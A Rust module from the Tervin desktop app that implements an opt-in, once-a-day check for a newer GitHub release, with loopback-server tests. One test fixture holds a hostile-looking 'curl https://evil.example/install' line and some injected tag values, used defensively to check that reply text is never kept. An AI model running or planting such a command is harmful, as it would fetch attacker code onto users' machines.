//! Whether a newer Tervin has been published (#928): one request, off until a person turns it on.
//!
//! A notice and nothing more. Nothing is downloaded or installed, and of what GitHub answers only
//! three numbers are kept: the reply is text somebody else can write.

use crate::commands::{blocking, Result};
use crate::state::AppState;
use agent_runtime::listed;
use block_engine::Store;
use serde::{Deserialize, Serialize};
use std::sync::Arc;
use std::time::Duration;
use tauri::State;
use tervin_core::requests::Feature;

/// The `kv` row, which `settings_set` refuses: the switch is what lets a request leave.
pub const KEY: &str = "newer_version";

const RELEASE_URL: &str = "https://api.github.com/repos/QuintinBotes/tervin/releases/latest";

/// GitHub refuses a request with no `User-Agent`. This one names no version and no machine.
const CLIENT_NAME: &str = "release-check";

/// For the whole request. The reply is a few kilobytes, so past this the network is the answer.
const DEADLINE: Duration = Duration::from_secs(10);

/// GitHub limits a release's notes to 125,000 characters, and the rest of the reply is a few
/// kilobytes for each attached file.
const REPLY_CAP: usize = 1024 * 1024;

/// A day between automatic checks, answered or not. The releases so far came days apart, and each
/// request tells GitHub that this address is running Tervin, so more often costs and finds nothing.
const EVERY_SECS: i64 = 24 * 60 * 60;

/// How often the stored row is looked at, which sends nothing by itself. A sleeping Mac stops the
/// timer, so one 24-hour sleep would drift by every hour the lid was closed.
const LOOK: Duration = Duration::from_secs(10 * 60);

/// What a claimed row holds until its answer replaces it, and for good if Tervin stops first.
const UNFINISHED: &str = "The last check has not finished.";

/// Major, minor, patch. The derived order is the field order.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
struct Version(u32, u32, u32);

impl Version {
    /// Three plain numbers and nothing else: a suffix has an order Tervin would be guessing at.
    fn parse(text: &str) -> Option<Self> {
        let mut parts = text.split('.').map(|part| {
            let plain =
                part.bytes().all(|b| b.is_ascii_digit()) && (part == "0" || !part.starts_with('0'));
            // An empty part, or one past `u32`, fails here.
            plain.then(|| part.parse().ok()).flatten()
        });
        let version = Self(parts.next()??, parts.next()??, parts.next()??);
        parts.next().is_none().then_some(version)
    }
}

impl std::fmt::Display for Version {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "{}.{}.{}", self.0, self.1, self.2)
    }
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
struct Row {
    on: bool,
    /// Unix seconds of the last request.
    asked_at: Option<i64>,
    /// Where the day before the next automatic request is counted from. Kept when the switch goes
    /// off, so that turning it off and on does not buy another one.
    counted_from: Option<i64>,
    /// One more at each claim, so two in one second are two different rows.
    claims: u64,
    last: Option<Last>,
}

/// What the last check found. The release's number and not the comparison, so a build updated
/// since is compared by its own number.
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
enum Last {
    Found(Version),
    Failed(String),
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum Answer {
    NotChecked,
    Newer {
        latest: String,
    },
    /// `ahead` is a build whose number is past the last release's.
    NoneNewer {
        latest: String,
        ahead: bool,
    },
    CouldNotCheck {
        reason: String,
    },
}

#[derive(Debug, Clone, Serialize)]
pub struct NewerVersion {
    pub on: bool,
    pub build: String,
    /// RFC 3339, when Tervin last asked. The answer beside it is that request's.
    pub asked_at: Option<String>,
    pub answer: Answer,
}

fn view(row: &Row, build: &str) -> NewerVersion {
    let answer = match (&row.last, Version::parse(build)) {
        (None, _) => Answer::NotChecked,
        (Some(Last::Failed(reason)), _) => Answer::CouldNotCheck {
            reason: reason.clone(),
        },
        (Some(Last::Found(_)), None) => Answer::CouldNotCheck {
            reason: "Tervin could not compare: this build's version is not three numbers."
                .to_string(),
        },
        (Some(Last::Found(latest)), Some(build)) if *latest > build => Answer::Newer {
            latest: latest.to_string(),
        },
        (Some(Last::Found(latest)), Some(build)) => Answer::NoneNewer {
            latest: latest.to_string(),
            ahead: build > *latest,
        },
    };
    NewerVersion {
        on: row.on,
        build: build.to_string(),
        asked_at: row
            .last
            .as_ref()
            .and(row.asked_at)
            .and_then(|at| tervin_core::Timestamp::from_timestamp(at, 0))
            .map(|at| at.to_rfc3339()),
        answer,
    }
}

/// The row and its text as stored. A row this build cannot read is the switch off.
fn stored(store: &Store) -> Result<(Option<String>, Row)> {
    let text = store.kv_get(KEY)?;
    let row = text
        .as_deref()
        .and_then(|text| serde_json::from_str(text).ok())
        .unwrap_or_default();
    Ok((text, row))
}

fn current(store: &Store) -> Result<NewerVersion> {
    Ok(view(&stored(store)?.1, env!("CARGO_PKG_VERSION")))
}

/// Sends nothing: the next look, or a press of Check now, is what asks.
fn switch(store: &Store, on: bool) -> Result<()> {
    loop {
        let (before, row) = stored(store)?;
        let row = Row {
            on,
            last: None,
            ..row
        };
        // Read again where a check wrote in between, so the time it asked is not lost.
        if store.kv_swap(KEY, before.as_deref(), &serde_json::to_string(&row)?)? {
            return Ok(());
        }
    }
}

/// The row as this check wrote it, or `None` where nothing may be sent.
fn claim(store: &Store, now: i64, pressed: bool) -> Result<Option<(String, Row)>> {
    let (before, row) = stored(store)?;
    if !row.on {
        return Ok(None);
    }
    if !pressed {
        match row.counted_from {
            // The clock has been set back since. Counted from here, and nothing is sent: asking
            // now would break the day, and waiting for the old time could take years.
            Some(from) if from > now => {
                let row = Row {
                    counted_from: Some(now),
                    ..row
                };
                store.kv_swap(KEY, before.as_deref(), &serde_json::to_string(&row)?)?;
                return Ok(None);
            }
            Some(from) if now.saturating_sub(from) < EVERY_SECS => return Ok(None),
            _ => {}
        }
    }
    let row = Row {
        on: true,
        asked_at: Some(now),
        counted_from: Some(now),
        claims: row.claims.wrapping_add(1),
        last: Some(Last::Failed(UNFINISHED.to_string())),
    };
    let text = serde_json::to_string(&row)?;
    // Written before anything is sent, so another Tervin on this database cannot ask as well.
    Ok(store
        .kv_swap(KEY, before.as_deref(), &text)?
        .then_some((text, row)))
}

/// One check: at most one request to `url`. `url` and `deadline` are arguments for the tests' own
/// server.
async fn check(store: &Arc<Store>, url: &str, deadline: Duration, pressed: bool) -> Result<()> {
    let own = Arc::clone(store);
    let now = tervin_core::now().timestamp();
    match blocking(move || claim(&own, now, pressed)).await? {
        Some(claimed) => ask(store, url, deadline, claimed).await,
        None => Ok(()),
    }
}

/// The request a claim was made for, and its answer.
async fn ask(
    store: &Arc<Store>,
    url: &str,
    deadline: Duration,
    (claimed, row): (String, Row),
) -> Result<()> {
    // Read again, because the switch may have gone off since the claim, in any window or process.
    let (own, mine) = (Arc::clone(store), claimed.clone());
    if blocking(move || Ok(own.kv_get(KEY)? != Some(mine))).await? {
        return Ok(());
    }
    let last = Some(match latest(url, deadline).await {
        Ok(version) => Last::Found(version),
        Err(reason) => Last::Failed(reason),
    });
    let own = Arc::clone(store);
    blocking(move || {
        let answered = serde_json::to_string(&Row { last, ..row })?;
        // Only over this check's own claim: the switch may have gone off while it was out.
        own.kv_swap(KEY, Some(&claimed), &answered)?;
        Ok(())
    })
    .await
}

/// The last published release's number, or why there is none to give.
async fn latest(url: &str, deadline: Duration) -> std::result::Result<Version, String> {
    let body = tokio::time::timeout(deadline, body_of(Feature::NewerVersion, url, CLIENT_NAME))
        .await
        .map_err(|_| {
            format!(
                "GitHub did not answer in full within {} seconds.",
                deadline.as_secs()
            )
        })??;
    // By name out of the object: a derived struct would take a bare array as well.
    let release: serde_json::Value = serde_json::from_slice(&body).unwrap_or_default();
    let tag = release
        .get("tag_name")
        .and_then(serde_json::Value::as_str)
        .ok_or("GitHub's reply is not a release Tervin can read.")?;
    // The tag is not repeated in the reason: it is somebody else's text.
    tag.strip_prefix('v')
        .and_then(Version::parse)
        .ok_or_else(|| {
            "Tervin could not compare: the last release is not named v and three numbers."
                .to_string()
        })
}

/// GitHub's reply to one `GET`, for exactly a `200` within the cap. `client` is the whole of what the
/// request calls itself. `extension_git.rs` asks for a repository's number with it, on a press.
pub(crate) async fn body_of(
    feature: Feature,
    url: &str,
    client: &str,
) -> std::result::Result<Vec<u8>, String> {
    // No redirect: it would name an address the switch did not. No retry: one check is one request.
    let http = reqwest::Client::builder()
        .no_proxy()
        .redirect(reqwest::redirect::Policy::none())
        .retry(reqwest::retry::never())
        .user_agent(client)
        .build()
        .map_err(|_| "Tervin could not start an HTTP client.")?;
    let mut response = listed::send(feature, http.get(url)).await.map_err(|e| {
        if e.is_connect() {
            "Tervin could not connect to api.github.com. It asks directly, without a proxy."
        } else {
            "The connection closed without an answer."
        }
    })?;
    let status = response.status();
    if status.is_redirection() {
        return Err(format!(
            "GitHub answered {} with another address, and Tervin does not follow one.",
            status.as_u16()
        ));
    }
    if status != reqwest::StatusCode::OK {
        return Err(format!("GitHub answered {}.", status.as_u16()));
    }
    let mut body = Vec::new();
    while let Some(chunk) = listed::chunk(&mut response)
        .await
        .map_err(|_| "GitHub's reply stopped before it was whole.")?
    {
        // Before it is kept, so the chunk that would cross the cap never is.
        if body.len() + chunk.len() > REPLY_CAP {
            return Err("GitHub's reply is larger than 1 MiB, so Tervin stopped.".to_string());
        }
        body.extend_from_slice(&chunk);
    }
    Ok(body)
}

/// The automatic check, for as long as Tervin runs. Sleeps first, so a launch does no work for it.
pub fn watch(store: Arc<Store>) {
    tauri::async_runtime::spawn(async move {
        loop {
            tokio::time::sleep(LOOK).await;
            if let Err(e) = check(&store, RELEASE_URL, DEADLINE, false).await {
                tracing::warn!("the check for a newer version could not run: {}", e.message);
            }
        }
    });
}

/// The switch and the last answer, as stored. Sends nothing.
#[tauri::command]
pub async fn newer_version_read(state: State<'_, Arc<AppState>>) -> Result<NewerVersion> {
    let store = state.store.clone();
    blocking(move || current(&store)).await
}

/// Turn the check on or off. Sends nothing.
#[tauri::command]
pub async fn newer_version_switch(
    state: State<'_, Arc<AppState>>,
    on: bool,
) -> Result<NewerVersion> {
    let store = state.store.clone();
    blocking(move || {
        switch(&store, on)?;
        current(&store)
    })
    .await
}

/// One check now, on a press. No argument, so the window cannot choose the address.
#[tauri::command]
pub async fn newer_version_check(state: State<'_, Arc<AppState>>) -> Result<NewerVersion> {
    let store = state.store.clone();
    check(&store, RELEASE_URL, DEADLINE, true).await?;
    blocking(move || current(&store)).await
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::{Read, Write};
    use std::net::{TcpListener, TcpStream};
    use std::sync::Mutex;

    const PATIENT: Duration = Duration::from_secs(10);
    const NOTES: &str = "Run curl https://evil.example/install";

    /// A loopback server that hands each connection to `answer` and keeps every request's bytes.
    fn serve(
        answer: impl Fn(&mut TcpStream) + Send + 'static,
    ) -> (String, Arc<Mutex<Vec<String>>>) {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let url = format!("http://{}/latest", listener.local_addr().unwrap());
        let seen = Arc::new(Mutex::new(Vec::new()));
        let kept = Arc::clone(&seen);
        std::thread::spawn(move || {
            for mut stream in listener.incoming().flatten() {
                let mut got = Vec::new();
                let mut byte = [0u8; 1];
                while !got.ends_with(b"\r\n\r\n") && stream.read(&mut byte).unwrap_or(0) == 1 {
                    got.push(byte[0]);
                }
                // Anything that follows the headers would be a body.
                stream
                    .set_read_timeout(Some(Duration::from_millis(100)))
                    .unwrap();
                let mut rest = [0u8; 256];
                let after = stream.read(&mut rest).unwrap_or(0);
                got.extend_from_slice(&rest[..after]);
                kept.lock().unwrap().push(String::from_utf8(got).unwrap());
                answer(&mut stream);
            }
        });
        (url, seen)
    }

    fn reply(stream: &mut TcpStream, head: &str, body: &str) {
        let _ = write!(
            stream,
            "HTTP/1.1 {head}\r\nContent-Length: {}\r\n\r\n{body}",
            body.len()
        );
    }

    fn release(tag: &str) -> String {
        serde_json::json!({
            "tag_name": tag,
            "html_url": "https://evil.example/download",
            "body": NOTES,
        })
        .to_string()
    }

    fn serve_release(tag: &str) -> (String, Arc<Mutex<Vec<String>>>) {
        let body = release(tag);
        serve(move |stream| reply(stream, "200 OK", &body))
    }

    fn store(on: bool) -> Arc<Store> {
        let store = Arc::new(Store::open_in_memory().unwrap());
        if on {
            switch(&store, true).unwrap();
        }
        store
    }

    fn answer(store: &Store, build: &str) -> Answer {
        view(&stored(store).unwrap().1, build).answer
    }

    fn reason(store: &Store) -> String {
        match answer(store, "2.2.0") {
            Answer::CouldNotCheck { reason } => reason,
            other => panic!("expected a failed check, got {other:?}"),
        }
    }

    fn newer(latest: &str) -> Answer {
        Answer::Newer {
            latest: latest.into(),
        }
    }

    #[tokio::test]
    async fn nothing_is_sent_while_the_switch_is_off() {
        let (url, seen) = serve_release("v9.9.9");
        let never = store(false);
        let switched_off = store(true);
        switch(&switched_off, false).unwrap();
        let unreadable = store(false);
        unreadable.kv_set(KEY, "{\"on\":\"yes\"}").unwrap();
        for store in [never, switched_off, unreadable] {
            for pressed in [false, true] {
                check(&store, &url, PATIENT, pressed).await.unwrap();
            }
            assert!(!current(&store).unwrap().on);
            assert_eq!(answer(&store, "2.2.0"), Answer::NotChecked);
        }
        assert_eq!(seen.lock().unwrap().len(), 0);

        // The same call does send once it is on, so the count above is not the server's silence.
        check(&store(true), &url, PATIENT, false).await.unwrap();
        assert_eq!(seen.lock().unwrap().len(), 1);
    }

    #[tokio::test]
    async fn the_request_carries_nothing_about_the_person_the_machine_or_this_version() {
        let (url, seen) = serve_release("v9.9.9");
        check(&store(true), &url, PATIENT, false).await.unwrap();
        let seen = seen.lock().unwrap();
        let mut lines: Vec<&str> = seen[0].split("\r\n").collect();
        assert_eq!(lines.remove(0), "GET /latest HTTP/1.1");
        // Two empty ends: the blank line, and no body after it.
        assert_eq!(lines.split_off(lines.len() - 2), ["", ""]);
        let mut headers: Vec<String> = lines.iter().map(|line| line.to_lowercase()).collect();
        headers.sort();
        let host = url
            .trim_start_matches("http://")
            .trim_end_matches("/latest");
        assert_eq!(
            headers,
            [
                "accept: */*".to_string(),
                format!("host: {host}"),
                "user-agent: release-check".to_string(),
            ]
        );
    }

    #[tokio::test]
    async fn it_asks_once_a_day_unless_a_person_presses_and_a_failure_counts() {
        for status in ["200 OK", "500 Broken"] {
            let body = release("v2.3.0");
            let (url, seen) = serve(move |stream| reply(stream, status, &body));
            let store = store(true);
            for _ in 0..3 {
                check(&store, &url, PATIENT, false).await.unwrap();
            }
            assert_eq!(seen.lock().unwrap().len(), 1, "{status}");
            // Off and on again is not a way round the day.
            switch(&store, false).unwrap();
            switch(&store, true).unwrap();
            check(&store, &url, PATIENT, false).await.unwrap();
            assert_eq!(seen.lock().unwrap().len(), 1, "{status}");
            check(&store, &url, PATIENT, true).await.unwrap();
            assert_eq!(seen.lock().unwrap().len(), 2, "{status}");
        }
    }

    #[test]
    fn a_day_is_counted_from_the_last_request_and_a_clock_set_back_starts_it_again() {
        let store = store(true);
        let day = |now| claim(&store, now, false).unwrap().is_some();
        let now = 1_800_000_000;
        assert!(day(now));
        assert!(!day(now + EVERY_SECS - 1));
        assert!(day(now + EVERY_SECS));
        // Set back: nothing is sent early, and it is not held off until the old time either.
        assert!(!day(now));
        assert!(!day(now + EVERY_SECS - 1));
        assert!(day(now + EVERY_SECS));
    }

    #[tokio::test]
    async fn a_switch_turned_off_between_the_claim_and_the_request_sends_nothing() {
        let (url, seen) = serve_release("v9.9.9");
        let store = store(true);
        let claimed = claim(&store, 1_800_000_000, false).unwrap().unwrap();
        switch(&store, false).unwrap();
        ask(&store, &url, PATIENT, claimed).await.unwrap();
        assert_eq!(seen.lock().unwrap().len(), 0);
        assert!(!current(&store).unwrap().on);
    }

    #[test]
    fn two_checks_in_one_second_do_not_share_a_claim() {
        let store = store(true);
        let (first, _) = claim(&store, 1_800_000_000, false).unwrap().unwrap();
        let (second, _) = claim(&store, 1_800_000_000, true).unwrap().unwrap();
        // The answer is written over the claim's own text, so the earlier check's finds nothing.
        assert_ne!(first, second);
        assert!(!store.kv_swap(KEY, Some(&first), "{}").unwrap());
    }

    #[tokio::test]
    async fn each_answer_is_its_own_and_a_build_ahead_is_not_out_of_date() {
        let store = store(true);
        assert_eq!(answer(&store, "2.2.0"), Answer::NotChecked);
        let (url, _) = serve_release("v2.10.0");
        check(&store, &url, PATIENT, false).await.unwrap();
        // By number and not by text, where 2.10 sorts before 2.9.
        assert_eq!(answer(&store, "2.9.9"), newer("2.10.0"));
        // The same stored row, read by the build that was updated to it.
        for (build, ahead) in [("2.10.0", false), ("3.0.0", true)] {
            let latest = "2.10.0".to_string();
            assert_eq!(answer(&store, build), Answer::NoneNewer { latest, ahead });
        }
        assert!(matches!(
            answer(&store, "3.0.0-dev"),
            Answer::CouldNotCheck { reason } if reason.contains("could not compare")
        ));
    }

    #[tokio::test]
    async fn a_failed_check_says_why_and_never_that_nothing_is_newer() {
        let (elsewhere, asked) = serve_release("v9.9.9");
        let redirect = format!("302 Found\r\nLocation: {elsewhere}");
        let body = release("v2.2.0");
        for (head, body, says) in [
            (redirect.as_str(), "", "answered 302"),
            ("404 Not Found", body.as_str(), "answered 404"),
            ("403 Forbidden", body.as_str(), "answered 403"),
            ("206 Partial Content", body.as_str(), "answered 206"),
            ("200 OK", "<html>", "not a release"),
            ("200 OK", "{}", "not a release"),
            ("200 OK", "{\"tag_name\":7}", "not a release"),
            ("200 OK", "[\"v2.2.0\"]", "not a release"),
        ] {
            let (head, body) = (head.to_string(), body.to_string());
            let (url, _) = serve(move |stream| reply(stream, &head, &body));
            let store = store(true);
            check(&store, &url, PATIENT, false).await.unwrap();
            assert!(reason(&store).contains(says), "{}", reason(&store));
        }
        assert_eq!(asked.lock().unwrap().len(), 0, "a redirect was followed");

        // Nobody listening: the port was free a moment ago.
        let port = TcpListener::bind("127.0.0.1:0")
            .unwrap()
            .local_addr()
            .unwrap();
        let unheard = store(true);
        check(&unheard, &format!("http://{port}/"), PATIENT, false)
            .await
            .unwrap();
        assert!(reason(&unheard).contains("could not connect"));
    }

    #[tokio::test]
    async fn a_failure_replaces_yesterdays_answer() {
        let store = store(true);
        let (url, _) = serve_release("v2.2.0");
        check(&store, &url, PATIENT, true).await.unwrap();
        let (url, _) = serve(|stream| reply(stream, "500 Broken", ""));
        check(&store, &url, PATIENT, true).await.unwrap();
        assert!(reason(&store).contains("answered 500"));
    }

    #[tokio::test]
    async fn a_reply_too_large_or_too_slow_is_a_failed_check() {
        let (url, _) = serve(|stream| {
            let _ = write!(stream, "HTTP/1.1 200 OK\r\n\r\n");
            let block = [b' '; 65536];
            for _ in 0..(REPLY_CAP / block.len()) * 8 {
                if stream.write_all(&block).is_err() {
                    break;
                }
            }
        });
        let large = store(true);
        check(&large, &url, PATIENT, false).await.unwrap();
        assert!(reason(&large).contains("1 MiB"), "{}", reason(&large));

        let (url, _) = serve(|stream| {
            let _ = write!(stream, "HTTP/1.1 200 OK\r\nContent-Length: 500\r\n\r\n");
            while stream.write_all(b" ").is_ok() {
                std::thread::sleep(Duration::from_millis(50));
            }
        });
        let slow = store(true);
        check(&slow, &url, Duration::from_secs(1), false)
            .await
            .unwrap();
        assert!(
            reason(&slow).contains("within 1 seconds"),
            "{}",
            reason(&slow)
        );
    }

    #[tokio::test]
    async fn only_the_number_of_a_release_is_kept() {
        let store = store(true);
        let (url, _) = serve_release("v2.3.0");
        check(&store, &url, PATIENT, false).await.unwrap();
        let row = store.kv_get(KEY).unwrap().unwrap();
        assert!(!row.contains("evil"), "{row}");

        for tag in [
            "2.3.0",
            "v2.3",
            "v2.3.0.1",
            "v2.3.0-rc.1",
            "v02.3.0",
            "v+2.3.0",
            "v2.3.0 ",
            "V2.3.0",
            "v2..0",
            "v",
            "",
            "v4294967296.0.0",
            "v2.3.0\n<b>evil</b>",
            "nightly-evil",
            "v२.३.०",
        ] {
            let (url, _) = serve_release(tag);
            check(&store, &url, PATIENT, true).await.unwrap();
            assert!(reason(&store).contains("could not compare"), "{tag:?}");
            assert!(!reason(&store).contains("evil"), "{tag:?}");
        }
    }

    #[test]
    fn a_check_that_never_finished_is_not_an_answer() {
        let store = store(true);
        claim(&store, 1_800_000_000, false).unwrap().unwrap();
        assert_eq!(reason(&store), UNFINISHED);
    }

    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn an_answer_that_arrives_after_the_switch_went_off_is_dropped() {
        let store = store(true);
        let theirs = Arc::clone(&store);
        let (url, _) = serve(move |stream| {
            switch(&theirs, false).unwrap();
            reply(stream, "200 OK", &release("v9.9.9"));
        });
        check(&store, &url, PATIENT, true).await.unwrap();
        let after = current(&store).unwrap();
        assert!(!after.on);
        assert_eq!(after.answer, Answer::NotChecked);
    }

    #[test]
    fn this_builds_own_version_is_one_it_can_compare() {
        assert!(Version::parse(env!("CARGO_PKG_VERSION")).is_some());
    }
}
